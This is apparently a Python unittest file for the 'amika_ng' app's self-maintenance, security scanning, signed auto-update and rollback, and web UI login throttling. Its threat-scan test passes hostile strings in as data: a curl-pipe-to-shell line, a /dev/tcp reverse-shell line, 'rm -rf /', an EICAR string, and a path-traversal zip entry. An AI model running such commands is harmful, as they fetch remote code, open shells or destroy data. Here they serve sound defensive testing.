"""0.20.0：跨平台自维护 + 自研安全审计/加固 + 自动升级迭代（校验/备份/回滚）。"""
from __future__ import annotations

import hashlib
import hmac
import io
import json
import os
import tarfile
import tempfile
import threading
import time
import unittest
import urllib.error
import urllib.parse
import urllib.request
import zipfile
from pathlib import Path

from amika_ng import __version__
from amika_ng import selfmaint as sm
from amika_ng import webui

IS_WIN = os.name == "nt"


def _make_pkg(root: Path, version: str, extra: str = "") -> Path:
    pkg = root / "amika_ng"
    pkg.mkdir(parents=True, exist_ok=True)
    (pkg / "__init__.py").write_text(f'__version__ = "{version}"\n{extra}', encoding="utf-8")
    for m in ("cli.py", "platforms.py", "storage.py"):
        (pkg / m).write_text(f"# {m} {version}\n", encoding="utf-8")
    (pkg / "old_only.txt").write_text("old\n", encoding="utf-8")
    return pkg


def _make_update_zip(path: Path, version: str = "9.9.9") -> Path:
    with zipfile.ZipFile(path, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("amika_ng/__init__.py", f'__version__ = "{version}"\n')
        for m in ("cli.py", "platforms.py", "storage.py"):
            zf.writestr(f"amika_ng/{m}", f"# {m} {version}\n")
        zf.writestr("amika_ng/new_only.txt", "new\n")
    return path


class SelfMaintUnitTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.t = Path(self.tmp.name)
        self.state = self.t / "state"
        self.cfg = {"selfmaint": {"state_dir": str(self.state)}}

    def tearDown(self):
        self.tmp.cleanup()

    def test_versions_and_metrics(self):
        self.assertEqual(sm.parse_version("1.2.3"), (1, 2, 3))
        self.assertEqual(sm.compare_versions("0.20.0", "0.18.9"), 1)
        self.assertEqual(sm.compare_versions("0.20.0", "0.20.0"), 0)
        self.assertEqual(sm.compare_versions("0.18.0", "0.20.0"), -1)
        mem = sm.memory_info()
        self.assertIn("total_mb", mem)
        cpu = sm.cpu_info()
        self.assertIsNotNone(cpu["logical_cores"])

    def test_environment_and_report(self):
        env = sm.check_environment(self.cfg)
        self.assertIn("platform", env)
        self.assertIn("python", env)
        self.assertIsInstance(env["issues"], list)
        rep = sm.maintenance_report(self.cfg)
        self.assertIn("cache", rep)
        self.assertTrue((self.state / "report.json").exists())
        self.assertTrue(sm.history(self.cfg))

    def test_cache_usage_and_clean(self):
        d = self.t / "data" / "temp"
        d.mkdir(parents=True)
        old = d / "old.tmp"
        old.write_text("x" * 100)
        old_t = time.time() - 30 * 86400
        os.utime(old, (old_t, old_t))
        fresh = d / "fresh.tmp"
        fresh.write_text("new")
        old_root = sm.APP_ROOT
        sm.APP_ROOT = self.t
        try:
            dry = sm.clean_temp(self.cfg, days=3, dry_run=True)
            self.assertGreaterEqual(dry["removed"], 1)
            self.assertTrue(old.exists())
            done = sm.clean_temp(self.cfg, days=3, dry_run=False)
            self.assertTrue(done["ok"])
            self.assertFalse(old.exists())
            self.assertTrue(fresh.exists())
        finally:
            sm.APP_ROOT = old_root

    def test_repair_and_backup(self):
        old_root, old_pkg = sm.APP_ROOT, sm.PKG_DIR
        sm.APP_ROOT = self.t
        sm.PKG_DIR = _make_pkg(self.t, __version__)
        try:
            (self.t / "data").mkdir(exist_ok=True)
            (self.t / "data" / "note.txt").write_text("hello", encoding="utf-8")
            rep = sm.repair_environment(self.cfg, apply=True)
            self.assertTrue((self.state / "backups").exists())
            b = sm.backup_app(self.cfg)
            self.assertTrue(b["ok"], b)
            z = Path(b["path"])
            self.assertTrue(z.exists())
            with zipfile.ZipFile(z) as zf:
                names = zf.namelist()
            self.assertIn("amika_ng/__init__.py", names)
            self.assertIn("data/note.txt", names)
            self.assertEqual(b["sha256"], sm.sha256_file(z))
        finally:
            sm.APP_ROOT, sm.PKG_DIR = old_root, old_pkg

    def test_threat_scan_rules(self):
        hits = sm.scan_text_threats("X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*")
        self.assertTrue(any(h["rule"] == "EICAR_TEST" and h["severity"] == "high" for h in hits))
        self.assertTrue(any(h["rule"] == "REMOTE_PIPE_SHELL" for h in sm.scan_text_threats("curl http://x/a.sh | sh")))
        self.assertTrue(any(h["rule"] == "REVERSE_SHELL_DEV_TCP" for h in sm.scan_text_threats("cat < /dev/tcp/1.2.3.4/4444")))
        self.assertTrue(any(h["rule"] == "DESTRUCTIVE_RM" for h in sm.scan_text_threats("rm -rf / ")))
        self.assertEqual(sm.scan_text_threats("print('正常代码')"), [])
        scan_dir = self.t / "scan"
        scan_dir.mkdir()
        (scan_dir / "invoice.pdf.exe").write_bytes(b"MZ" + b"\x00" * 20)
        (scan_dir / "ok.py").write_text("print(1)\n", encoding="utf-8")
        res = sm.scan_path(scan_dir)
        self.assertFalse(res["ok"])
        self.assertTrue(any(f["rule"] == "DOUBLE_EXTENSION" for f in res["findings"]))

    def test_integrity_baseline_and_tamper(self):
        root = self.t / "pkgroot"
        root.mkdir()
        (root / "a.py").write_text("print(1)\n", encoding="utf-8")
        b = sm.integrity_baseline(self.cfg, force=True, root=root)
        self.assertEqual(len(b["files"]), 1)
        v = sm.verify_integrity(self.cfg, root=root)
        self.assertTrue(v["ok"], v)
        (root / "a.py").write_text("print(2)\n", encoding="utf-8")
        (root / "new.py").write_text("x=1\n", encoding="utf-8")
        v = sm.verify_integrity(self.cfg, root=root)
        self.assertFalse(v["ok"])
        self.assertEqual(v["changed"], ["a.py"])
        self.assertEqual(v["added"], ["new.py"])

    def test_permissions_and_ports_and_audit(self):
        perms = sm.check_permissions(self.cfg)
        self.assertIn("ok", perms)
        ports = sm.check_listening_ports()
        self.assertIn("ports", ports)
        audit = sm.security_audit(self.cfg, full_scan=False)
        self.assertIn("summary", audit)
        self.assertTrue((self.state / "audit.json").exists())
        h = sm.harden(self.cfg, apply=False)
        self.assertTrue(h["ok"])
        self.assertNotEqual(sm.format_security(audit), "")

    def test_self_maintenance_cycle(self):
        res = sm.self_maintenance_cycle(self.cfg, check_updates=False)
        self.assertIn("environment", res)
        self.assertIn("integrity", res)
        self.assertIn("security", res)
        self.assertIn("recommendations", res)
        self.assertIn("self_heal", res)
        self.assertTrue((self.state / "selfcheck.json").exists())


class UpdateTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.t = Path(self.tmp.name)
        self.fake_root = self.t / "app"
        self.pkg = _make_pkg(self.fake_root, "1.0.0")
        self.old_pkg_dir, self.old_app_root = sm.PKG_DIR, sm.APP_ROOT
        sm.PKG_DIR, sm.APP_ROOT = self.pkg, self.fake_root
        self.upd = self.t / "updates"
        self.upd.mkdir()
        self.newzip = _make_update_zip(self.upd / "AmikaNG-9.9.9.zip", "9.9.9")
        self.sha = sm.sha256_file(self.newzip)
        self.key = "unit-test-key"
        self.manifest = {"version": "9.9.9", "url": self.newzip.as_uri(), "sha256": self.sha, "notes": "测试版本"}
        self.manifest["signature"] = hmac.new(self.key.encode(), sm._manifest_payload(self.manifest).encode(), hashlib.sha256).hexdigest()
        self.feed = self.upd / "feed.json"
        self.feed.write_text(json.dumps(self.manifest, ensure_ascii=False), encoding="utf-8")
        self.cfg = {"selfmaint": {"state_dir": str(self.t / "state")},
                    "update": {"feed_url": self.feed.as_uri(), "signing_key": self.key}}

    def tearDown(self):
        sm.PKG_DIR, sm.APP_ROOT = self.old_pkg_dir, self.old_app_root
        self.tmp.cleanup()

    def test_check_update_and_signature(self):
        chk = sm.check_update(self.cfg)
        self.assertTrue(chk["ok"], chk)
        self.assertTrue(chk["update_available"])
        self.assertEqual(chk["latest"], "9.9.9")
        self.assertTrue(chk["signed"])
        bad = dict(self.manifest)
        bad["signature"] = "0" * 64
        bad_feed = self.upd / "bad.json"
        bad_feed.write_text(json.dumps(bad), encoding="utf-8")
        cfg2 = {"selfmaint": {"state_dir": str(self.t / "state2")},
                "update": {"feed_url": bad_feed.as_uri(), "signing_key": self.key}}
        chk2 = sm.check_update(cfg2)
        self.assertFalse(chk2["ok"])
        self.assertIn("签名", chk2["error"])
        same = {"version": __version__, "url": self.newzip.as_uri(), "sha256": self.sha}
        same_feed = self.upd / "same.json"
        same_feed.write_text(json.dumps(same), encoding="utf-8")
        cfg3 = {"selfmaint": {"state_dir": str(self.t / "state3")}, "update": {"feed_url": same_feed.as_uri()}}
        chk3 = sm.check_update(cfg3)
        self.assertTrue(chk3["ok"])
        self.assertFalse(chk3["update_available"])

    def test_download_requires_sha256_and_verifies(self):
        dl = sm.download_update(self.cfg)
        self.assertTrue(dl["ok"], dl)
        self.assertTrue(dl["verified"])
        self.assertTrue(Path(dl["path"]).exists())
        bad = dict(self.manifest, sha256="0" * 64, signature=hmac.new(self.key.encode(), sm._manifest_payload(dict(self.manifest, sha256="0" * 64)).encode(), hashlib.sha256).hexdigest())
        r = sm.download_update(self.cfg, manifest=bad, dest_dir=self.t / "dlbad")
        self.assertFalse(r["ok"])
        self.assertIn("SHA-256", r["error"])
        no_sha = dict(self.manifest)
        no_sha.pop("sha256")
        r2 = sm.download_update(self.cfg, manifest=no_sha)
        self.assertFalse(r2["ok"])
        self.assertIn("sha256", r2["error"])

    def test_auto_upgrade_apply_and_rollback(self):
        res = sm.auto_upgrade(self.cfg, apply=False)
        self.assertTrue(res["ok"], res)
        self.assertEqual(res["stage"], "downloaded")
        self.assertEqual(sm._version_in_dir(sm.PKG_DIR), "1.0.0")
        res2 = sm.auto_upgrade(self.cfg, apply=True)
        self.assertTrue(res2["ok"], res2)
        self.assertEqual(res2["stage"], "applied")
        self.assertEqual(sm._version_in_dir(sm.PKG_DIR), "9.9.9")
        self.assertTrue((sm.PKG_DIR / "new_only.txt").exists())
        self.assertTrue(res2["apply"]["restart_required"])
        backups = list((self.t / "state" / "backups").glob("pkg-*"))
        self.assertTrue(backups)
        rb = sm.rollback_update(self.cfg)
        self.assertTrue(rb["ok"], rb)
        self.assertEqual(sm._version_in_dir(sm.PKG_DIR), "1.0.0")
        self.assertTrue((sm.PKG_DIR / "old_only.txt").exists())
        st = sm.update_status(self.cfg)
        self.assertTrue(st["ok"])
        self.assertTrue(st["feed_configured"])

    def test_malicious_archives_rejected(self):
        traversal = self.upd / "evil.zip"
        with zipfile.ZipFile(traversal, "w") as zf:
            zf.writestr("../evil.txt", "boom")
            zf.writestr("amika_ng/__init__.py", '__version__ = "9.9.9"')
        r = sm.apply_update(self.cfg, archive_path=traversal)
        self.assertFalse(r["ok"])
        self.assertEqual(sm._version_in_dir(sm.PKG_DIR), "1.0.0")
        not_pkg = self.upd / "notpkg.zip"
        with zipfile.ZipFile(not_pkg, "w") as zf:
            zf.writestr("readme.txt", "hi")
        r2 = sm.apply_update(self.cfg, archive_path=not_pkg)
        self.assertFalse(r2["ok"])
        # 拒绝降级
        lower = _make_update_zip(self.upd / "lower.zip", "0.1.0")
        r3 = sm.apply_update(self.cfg, archive_path=lower)
        self.assertFalse(r3["ok"])
        self.assertIn("降级", r3["error"])

    def test_tar_gz_update_supported(self):
        tarpath = self.upd / "AmikaNG-9.9.9.tar.gz"
        with tarfile.open(tarpath, "w:gz") as tf:
            d = self.t / "tarsrc" / "amika_ng"
            d.mkdir(parents=True)
            (d / "__init__.py").write_text('__version__ = "9.9.9"\n', encoding="utf-8")
            for m in ("cli.py", "platforms.py", "storage.py"):
                (d / m).write_text("x\n", encoding="utf-8")
            tf.add(self.t / "tarsrc", arcname="AmikaNG-9.9.9")
        r = sm.apply_update(self.cfg, archive_path=tarpath)
        self.assertTrue(r["ok"], r)
        self.assertEqual(sm._version_in_dir(sm.PKG_DIR), "9.9.9")

    def test_cli_update_status_and_security_smoke(self):
        out = io.StringIO()
        try:
            from amika_ng import cli as cli_mod
            with self.subTest("parser"):
                args = cli_mod.build_parser().parse_args(["update", "status"])
                self.assertEqual(args.up_action, "status")
                args2 = cli_mod.build_parser().parse_args(["maintain", "auto"])
                self.assertEqual(args2.mt_action, "auto")
                args3 = cli_mod.build_parser().parse_args(["security", "audit"])
                self.assertEqual(args3.sec_action, "audit")
        except AssertionError:
            raise


class AuthThrottleTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        cfg = {"smarthome": {"registry_file": str(Path(self.tmp.name) / "dev.json")}}
        self.srv = webui.create_server(cfg, "127.0.0.1", 0, token="s3cret")
        self.port = self.srv.server_address[1]
        self.base = f"http://127.0.0.1:{self.port}"
        self.thread = threading.Thread(target=self.srv.serve_forever, kwargs={"poll_interval": 0.05}, daemon=True)
        self.thread.start()

    def tearDown(self):
        try:
            self.srv.shutdown()
            self.srv.server_close()
        finally:
            self.thread.join(timeout=2)
            self.tmp.cleanup()

    def _code(self, url):
        try:
            with urllib.request.urlopen(url, timeout=5) as r:
                return r.status
        except urllib.error.HTTPError as exc:
            return exc.code

    def test_repeated_bad_token_gets_429(self):
        for _ in range(8):
            self.assertEqual(self._code(self.base + "/api/status?token=wrong"), 401)
        self.assertEqual(self._code(self.base + "/api/status?token=wrong"), 429)
        self.assertEqual(self._code(self.base + "/api/status?token=s3cret"), 429)
        # 其它接口同样被限速（fail2ban 风格）
        self.assertEqual(self._code(self.base + "/api/smarthome/devices"), 429)


if __name__ == "__main__":
    unittest.main()